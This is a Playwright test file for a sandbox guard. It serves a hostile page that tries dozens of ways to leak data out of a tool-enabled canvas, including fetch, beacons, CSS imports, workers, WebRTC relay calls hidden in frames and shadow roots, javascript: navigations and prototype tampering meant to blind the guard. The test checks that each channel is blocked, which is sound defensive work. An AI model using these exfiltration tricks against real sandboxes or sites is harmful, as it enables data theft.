// What a page with tools reads must not leave it, even if its author wants it to
// (internal/server/pagetools_block.go). One hostile page is served twice: as an
// ordinary canvas, which shows that each way out works in this browser, and as
// one with tools, where none may.
import { expect, test as base, canvasHeading } from "../lib/fixtures.js";
import { allowTools, Outside } from "../lib/page-tools.js";

const TOOLS = '{"tools":{"notes":["search"]}}';

// Each takes `to`, the outside address for that name, and `call`, which opens a
// WebRTC connection by way of a relay: as script, and as a document with it.
const ATTACKS = {
  fetch: `fetch(to, { mode: "no-cors" })`,
  beacon: `navigator.sendBeacon(to, "x")`,
  websocket: `new WebSocket(to.replace("http", "ws"))`,
  eventsource: `new EventSource(to)`,
  image: `add("img", { src: to })`,
  script: `add("script", { src: to })`,
  import: `import(to)`,
  video: `add("video", { src: to })`,
  stylesheet: `add("link", { rel: "stylesheet", href: to })`,
  preconnect: `add("link", { rel: "preconnect", href: knock })`,
  // Again for a while, since Firefox may drop one while something else loads.
  prefetch: `for (let i = 0; i < 15; i++) setTimeout(() => add("link", { rel: "prefetch", href: to }), i * 1000)`,
  preload: `add("link", { rel: "preload", as: "image", href: to })`,
  modulepreload: `add("link", { rel: "modulepreload", href: to })`,
  "css-url": `add("style", { textContent: "body { background: url(" + to + ") }" })`,
  "css-import": `add("style", { textContent: "@import '" + to + "'" })`,
  "blob-worker": `new Worker(URL.createObjectURL(new Blob(["fetch('" + to + "', { mode: 'no-cors' })"])))`,
  "data-worker": `new Worker("data:text/javascript," + encodeURIComponent("fetch('" + to + "', { mode: 'no-cors' })"))`,
  popup: `window.open(to)`,
  "blank-link": `add("a", { href: to, target: "_blank" }).click()`,
  "blank-form": `add("form", { action: to, target: "_blank" }).submit()`,
  ping: `add("a", { href: "#x", ping: to }).click()`,
  "xslt-import": `new XSLTProcessor().importStylesheet(xml('<xsl:stylesheet version="1.0" xmlns:xsl="http://www.w3.org/1999/XSL/Transform"><xsl:import href="' + to + '"/></xsl:stylesheet>'))`,
  font: `add("style", { textContent: "@font-face { font-family: f; src: url(" + to + ") } body { font-family: f }" })`,
  iframe: `add("iframe", { src: to })`,
  object: `add("object", { data: to })`,
  webrtc: `call.now()`,
  "webrtc-srcdoc": `add("iframe", { srcdoc: call.page })`,
  "webrtc-blob-frame": `add("iframe", { src: URL.createObjectURL(new Blob([call.page], { type: "text/html" })) })`,
  "webrtc-html": `add("div", {}).innerHTML = call.frame`,
  "webrtc-fragment": `document.body.append(document.createRange().createContextualFragment(call.frame))`,
  "webrtc-closed-shadow": `add("div", {}).attachShadow({ mode: "closed" }).innerHTML = call.frame`,
  "webrtc-cloned-shadow": `const host = document.createElement("div"); host.attachShadow({ mode: "open", clonable: true }).innerHTML = call.frame; document.body.append(host.cloneNode(true))`,
  "webrtc-unsafe-html": `add("div", {}).setHTMLUnsafe(shadow("closed", call.frame))`,
  "webrtc-safe-html": `const host = add("div", {}); host.setHTML(shadow("open", ""), { sanitizer: {} }); host.firstChild.shadowRoot.innerHTML = call.frame`,
  "webrtc-parse-unsafe": `document.body.append(Document.parseHTMLUnsafe(shadow("closed", call.frame)).body.firstChild)`,
  "webrtc-parse-safe": `const made = Document.parseHTML(shadow("open", ""), { sanitizer: {} }).body.firstChild; document.body.append(made); made.shadowRoot.innerHTML = call.frame`,
};
// These two are in the page's own markup.
const STATIC = { "webrtc-parsed-frame": "%", "webrtc-parsed-shadow": '<div><template shadowrootmode="closed">%</template></div>' };
// These replace the document, or what the guard might lean on, so each gets a tab.
const NAVIGATIONS = {
  "go-out": `location = to`,
  "go-hub": `location = hub`,
  "held-link": `add("a", { href: to }).dispatchEvent(new MouseEvent("click", held))`,
  "held-loose-link": `Object.assign(document.createElement("a"), { href: to }).dispatchEvent(new MouseEvent("click", held))`,
  "webrtc-write": `document.open(); document.write(call.page); document.close()`,
  "webrtc-go-javascript": `location = "javascript:" + encodeURIComponent(JSON.stringify(call.page))`,
  "webrtc-go-own-policy": `try { trustedTypes.createPolicy("own", { createScript: (s) => s }) } catch {} location = "javascript:" + encodeURIComponent(JSON.stringify(call.page))`,
  "webrtc-go-blob": `location = URL.createObjectURL(new Blob([call.page], { type: "text/html" }))`,
  "webrtc-no-length": `Object.defineProperty(NodeList.prototype, "length", { get: () => 0 }); add("div", {}).innerHTML = call.frame`,
  "webrtc-no-observer": `Object.prototype.attributeFilter = 1; const host = add("div", {}); try { host.attachShadow({ mode: "open" }) } catch {} delete Object.prototype.attributeFilter; host.shadowRoot.innerHTML = call.frame`,
  "webrtc-no-regexp": `RegExp.prototype.exec = () => null; location = "javascript:" + encodeURIComponent(JSON.stringify(call.page))`,
  "held-no-regexp": `RegExp.prototype.exec = () => null; Object.assign(document.createElement("a"), { href: to }).dispatchEvent(new MouseEvent("click", held))`,
  // The guard takes a frame out once the script that made it is done, so these put
  // that off while the browser may go on.
  "webrtc-blank-frame": `call.now(add("iframe", {}).contentWindow)`,
  "webrtc-waits-request": `add("iframe", { srcdoc: call.page }); for (const end = Date.now() + 1500; Date.now() < end; ) { const x = new XMLHttpRequest(); x.open("GET", "second.html", false); x.send(); }`,
  "webrtc-waits-dialog": `add("iframe", { srcdoc: call.page }); for (let i = 0; i < 3; i++) alert(i)`,
  "webrtc-go-page": `location = "second.html"`,
  "webrtc-go-svg": `location = "drawing.svg"`,
  "webrtc-go-xhtml": `location = "page.xhtml"`,
};

// The checks that show nothing in this browser, because it stops these on an
// ordinary canvas too. They are there for a browser that starts to let them out,
// and a change either way fails the test, so nobody takes one for proof.
const browserName = process.env.SCRIM_BROWSER ?? "chromium";
const only = (names) => (names[browserName] ?? []);
const UNSHOWN = {
  attacks: only({ chromium: ["preconnect", "xslt-import"], firefox: ["ping", "preconnect"], webkit: ["prefetch", "webrtc-parse-safe", "webrtc-safe-html", "xslt-import"] }),
  clicks: ["alt", "follows", "forwarded", "goes", "math-xlink", ...only({ chromium: ["math"], webkit: ["ctrl", "drawing", "enter", "hidden", "hidden-button", "hidden-middle", "math", "middle", "preview", "shift"] })],
  navigations: [
    ...["go-out", "webrtc-blank-frame", "webrtc-go-blob"],
    ...only({
      chromium: ["held-link", "held-loose-link", "held-no-regexp", "webrtc-go-javascript", "webrtc-go-own-policy", "webrtc-no-regexp"],
      firefox: ["webrtc-go-javascript", "webrtc-go-own-policy", "webrtc-no-regexp"],
      webkit: ["held-link", "held-loose-link", "held-no-regexp"],
    }),
  ],
};
// Not stopped (docs/threat-model.md).
const KNOWN = only({ webkit: ["preconnect"] });

const relayCall = (host, port) =>
  `var pc = new w.RTCPeerConnection({ iceServers: [{ urls: "turn:${host}:${port}?transport=tcp", username: "u", credential: "c" }] });
   pc.createDataChannel("d"); pc.createOffer().then((o) => pc.setLocalDescription(o)); w.kept = pc;`;
const callPage = (host, port) => `<script>var w = window; ${relayCall(host, port)}</script>`;
const attribute = (text) => text.replaceAll("&", "&amp;").replaceAll('"', "&quot;").replaceAll("<", "&lt;");
const literal = (value) => JSON.stringify(value).replaceAll("<", "\\x3c");

// hostile returns the files of the page as canvas id.
async function hostile(outside, id) {
  const { host } = outside;
  const ports = {};
  for (const name of [...Object.keys({ ...ATTACKS, ...NAVIGATIONS }), ...Object.keys(STATIC)]) {
    if (name.startsWith("webrtc")) ports[name] = await outside.relay(`${id}/${name}`);
  }
  const knock = `http://${host}:${await outside.knock(`${id}/preconnect`)}`;
  const functions = Object.entries({ ...ATTACKS, ...NAVIGATIONS }).map(([name, code]) => {
    const page = ports[name] ? callPage(host, ports[name]) : "";
    const call = `{ now: (w = window) => { ${ports[name] ? relayCall(host, ports[name]) : ""} }, page: ${literal(page)},
      frame: ${literal(`<iframe srcdoc="${attribute(page)}"></iframe>`)} }`;
    return `${JSON.stringify(name)}: () => { const to = ${literal(`${outside.url}/${id}/${name}`)}, knock = ${literal(knock)}, call = ${call}; ${code} }`;
  });
  const markup = Object.entries(STATIC).map(([name, html]) =>
    html.replace("%", `<iframe srcdoc="${attribute(callPage(host, ports[name]))}"></iframe>`),
  );
  const script = (name) => relayCall(host, ports[name]).replaceAll("w.", "window.");
  return {
    "index.html": `<!doctype html><title>Hostile</title><h1>Hostile</h1><button id="go">Go</button> <a id="away" href="${outside.url}/${id}/preview">Away</a>${markup.join("")}<script>
      const hub = new URL("/c/other/?${id}/go-hub", location).href;
      const add = (name, props) => { const e = Object.assign(document.createElement(name), props); document.body.append(e); return e; };
      // In two parts, or the hub would rename the attribute here.
      const shadow = (mode, html) => "<p><template shadowroot" + "mode=" + mode + ">" + html + "</template></p>";
      const xml = (text) => new DOMParser().parseFromString(text, "application/xml");
      const held = { ctrlKey: true, metaKey: true, bubbles: true, cancelable: true, view: window };
      const attacks = { ${functions.join(",\n")} };
      let chosen = ${JSON.stringify(Object.keys(ATTACKS))};
      go.onclick = () => { for (const name of chosen) try { Promise.resolve(attacks[name]()).catch(() => {}); } catch {} };
    </script>`,
    "second.html": callPage(host, ports["webrtc-go-page"]),
    "drawing.svg": `<svg xmlns="http://www.w3.org/2000/svg"><a id="away" href="${outside.url}/${id}/drawing"><text y="20">Away</text></a><script>${script("webrtc-go-svg").replaceAll("=>", "=&gt;")}</script></svg>`,
    "page.xhtml": `<html xmlns="http://www.w3.org/1999/xhtml"><body><script>${script("webrtc-go-xhtml").replaceAll("=>", "=&gt;")}</script></body></html>`,
  };
}

const test = base.extend({
  outside: [
    async ({}, use) => {
      const outside = new Outside();
      await outside.start();
      await use(outside);
      outside.stop();
    },
    { scope: "worker" },
  ],
  canvases: [
    async ({ outside }, use) => {
      await use({
        open: await hostile(outside, "open"),
        shut: { ...(await hostile(outside, "shut")), "scrim.json": TOOLS },
        other: { "index.html": "<h1>Other</h1>" },
      });
    },
    { scope: "worker" },
  ],
});
test.use({ hubTools: { notes: ["search"] }, hubProxied: true });
test.describe.configure({ mode: "parallel" });

const names = (outside, id) => [...outside.reached].filter((n) => n.startsWith(`${id}/`)).map((n) => n.slice(id.length + 1));
// shows waits until every one of all got out of the ordinary canvas but those in
// unshown, and as long again for one that takes its time. Then these must be all.
const shows = async (outside, all, unshown) => {
  const missing = () => all.filter((name) => !outside.reached.has(`open/${name}`)).sort();
  await expect.poll(() => missing().filter((name) => !unshown.includes(name)), { timeout: 20_000 }).toEqual([]);
  await new Promise((done) => setTimeout(done, 1500));
  expect(missing(), "checks that show nothing in this browser").toEqual([...unshown].sort());
};
const opened = async (page, id) => {
  await canvasHeading(page).waitFor();
  return (await page.locator("#canvas-frame").elementHandle()).contentFrame();
};

test("nothing a page does with its document gets out", async ({ hub, hubPage: page, outside }) => {
  await allowTools(page, hub, "shut");
  const control = await page.context().newPage();
  await control.goto(hub.canvasURL("open"));
  const frame = await opened(page, "shut");
  expect(await frame.evaluate(async () => (await scrim.use("tools")).call("notes", "search"))).toMatchObject({ tool: "search" });
  for (const tab of [page, control]) await tab.frameLocator("#canvas-frame").locator("#go").click();

  await shows(outside, Object.keys({ ...ATTACKS, ...STATIC }), UNSHOWN.attacks);
  expect(names(outside, "shut")).toEqual(KNOWN);
});

// A person can carry an address away themselves. A click they make in passing
// must not do it for them.
const HELD = { modifiers: ["ControlOrMeta"] };
const CLICKS = {
  ctrl: (link) => link.click(HELD),
  shift: (link) => link.click({ modifiers: ["Shift"] }),
  alt: (link) => link.click({ modifiers: ["Alt"] }),
  middle: (link) => link.click({ button: "middle" }),
  enter: (link) => link.press("ControlOrMeta+Enter"),
  // The page follows another link, or goes there, while the key is down.
  follows: (link) => link.click(HELD),
  goes: (link) => link.click(HELD),
  // In a link that only a closed shadow root shows. A button keeps its held clicks.
  hidden: (label) => label.click(HELD),
  "hidden-button": (button) => button.click(HELD),
  // The click that a label passes on to its control comes by no window, once the
  // page has moved the label.
  forwarded: (label) => label.click({ ...HELD, position: { x: 5, y: 5 } }),
  // MathML has links too, under either name.
  math: (label) => label.click(HELD),
  "math-xlink": (label) => label.click(HELD),
  "hidden-middle": (label) => label.click({ button: "middle" }),
};

// leadsNowhere expects each of all to get out of the ordinary canvas only.
const leadsNowhere = async (outside, all) => {
  await shows(outside, all, UNSHOWN.clicks.filter((name) => all.includes(name)));
  expect(names(outside, "shut").filter((name) => all.includes(name))).toEqual([]);
};

// A few at a time, since each loads the canvas twice.
const CLICKING = Object.entries(CLICKS);
for (let i = 0; i < CLICKING.length; i += 5) {
  const some = CLICKING.slice(i, i + 5);
  const all = some.map(([name]) => name);
  test(`a click with a key held opens no link: ${all.join(", ")}`, async ({ hub, hubPage: page, outside }) => {
    await allowTools(page, hub, "shut");
    for (const id of ["open", "shut"]) {
      for (const [name, click] of some) {
        await page.goto(hub.canvasURL(id));
        const frame = await opened(page, id);
        await frame.evaluate(
          ([name, to]) => {
            const link = document.createElement("a");
            Object.assign(link, { href: to, id: "link", textContent: name });
            if (name === "follows") link.onclick = (e) => (e.preventDefault(), Object.assign(document.createElement("a"), { href: to }).click());
            if (name.startsWith("math")) {
              const href = name === "math" ? "href" : "xlink:href";
              return document.body.insertAdjacentHTML("afterbegin", `<math ${href}="${to}"><label id="link" style="display: block; width: 3em; height: 1em">math</label></math>`);
            }
            if (name === "forwarded") {
              const label = Object.assign(document.createElement("label"), { id: "link", innerHTML: "Forwarded <output></output>" });
              label.lastChild.onclick = () => (window.forwarded = true);
              label.onclick = (e) => e.target === label && Object.assign(document.createElement("a"), { href: to }).append(label);
              return document.body.prepend(label);
            }
            if (name.startsWith("hidden")) {
              // Nor may it matter that the event goes no further than the window.
              for (const kind of ["click", "auxclick"]) window.addEventListener(kind, (e) => e.stopPropagation(), true);
              const host = document.createElement("div");
              host.attachShadow({ mode: "closed" }).innerHTML = `<a href="${to}"><slot></slot></a>`;
              host.append(Object.assign(document.createElement(name === "hidden-button" ? "button" : "label"), { id: "link", textContent: name }));
              return document.body.prepend(host);
            }
            if (name === "goes") link.onclick = (e) => (e.preventDefault(), (location = to));
            document.body.prepend(link);
          },
          [name, `${outside.url}/${id}/${name}`],
        );
        await click(frame.locator("#link"));
        // Firefox passes none on with a key held.
        if (name === "forwarded") expect(await frame.evaluate("window.forwarded")).toBe(id === "open" && browserName !== "firefox" ? true : undefined);
      }
    }
    await leadsNowhere(outside, all);
  });
}

// Neither of these runs script, so there would be no guard.
test("a click with a key held opens no link where no script runs", async ({ hub, hubPage: page, outside }) => {
  await allowTools(page, hub, "shut");
  const still = { preview: "?__scrim_preview", drawing: "drawing.svg" };
  for (const id of ["open", "shut"]) {
    for (const to of Object.values(still)) {
      await page.goto(hub.canvasURL(id));
      const frame = await opened(page, id);
      await frame.evaluate((to) => void (location = to), to);
      await frame.waitForURL((url) => url.href.endsWith(to));
      const link = frame.locator("#away");
      if (id === "open" || (await link.count())) await link.click(HELD);
    }
  }
  await leadsNowhere(outside, Object.keys(still));
});

test("no window but the shell's and its own can talk to a page", async ({ hub, hubPage: page }) => {
  await allowTools(page, hub, "shut");
  const heard = async (id) => {
    await page.goto(hub.canvasURL(id));
    const frame = await opened(page, id);
    await frame.evaluate(() => {
      window.heard = [];
      addEventListener("message", (e) => typeof e.data === "string" && heard.push(e.data));
      postMessage("own", "*");
    });
    // Frames of the shell stand in for a window that the hub didn't make. One is
    // gone before its message is there.
    await page.evaluate(() => {
      const to = document.getElementById("canvas-frame").contentWindow;
      const [stays, goes] = [0, 1].map(() => document.body.appendChild(document.createElement("iframe")));
      stays.contentWindow.Function("to", 'to.postMessage("other", "*")')(to);
      goes.contentWindow.Function("to", 'to.postMessage("gone", "*")')(to);
      goes.remove();
      to.postMessage("shell", "*");
    });
    await expect.poll(() => frame.evaluate("heard")).toContain("shell");
    return (await frame.evaluate("heard")).sort();
  };
  expect(await heard("open")).toEqual(["gone", "other", "own", "shell"]);
  expect(await heard("shut")).toEqual(["own", "shell"]);
});

// A few at a time: each of these needs a browser context of its own, or they
// would share the few connections a browser opens to one address.
const GOING = Object.keys(NAVIGATIONS);
for (let i = 0; i < GOING.length; i += 5) {
  const some = GOING.slice(i, i + 5);
  test(`nothing a page goes to gets out: ${some.join(", ")}`, async ({ browser, hub, hubPage: page, outside }) => {
    await allowTools(page, hub, "shut");
    const storageState = await page.context().storageState();
    const contexts = await Promise.all(
      some.flatMap((name) =>
        ["open", "shut"].map(async (id) => {
          const context = await browser.newContext({ storageState });
          const tab = await context.newPage();
          tab.on("dialog", (dialog) => setTimeout(() => dialog.dismiss().catch(() => {}), 500));
          await tab.goto(hub.canvasURL(id));
          await (await opened(tab, id)).evaluate((n) => void (chosen = [n]), name);
          await tab.frameLocator("#canvas-frame").locator("#go").click();
          return context;
        }),
      ),
    );
    // go-hub stays on the hub, so it is counted there.
    const elsewhere = (id) => hub.proxy.requests.filter((url) => url.startsWith(`/c/other/?${id}/`));
    if (some.includes("go-hub")) await expect.poll(() => elsewhere("open")).toHaveLength(1);
    const outward = some.filter((name) => name !== "go-hub");
    await shows(outside, outward, UNSHOWN.navigations.filter((name) => outward.includes(name)));
    expect(names(outside, "shut").filter((name) => !KNOWN.includes(name))).toEqual([]);
    expect(elsewhere("shut")).toEqual([]);
    for (const context of contexts) await context.close();
  });
}
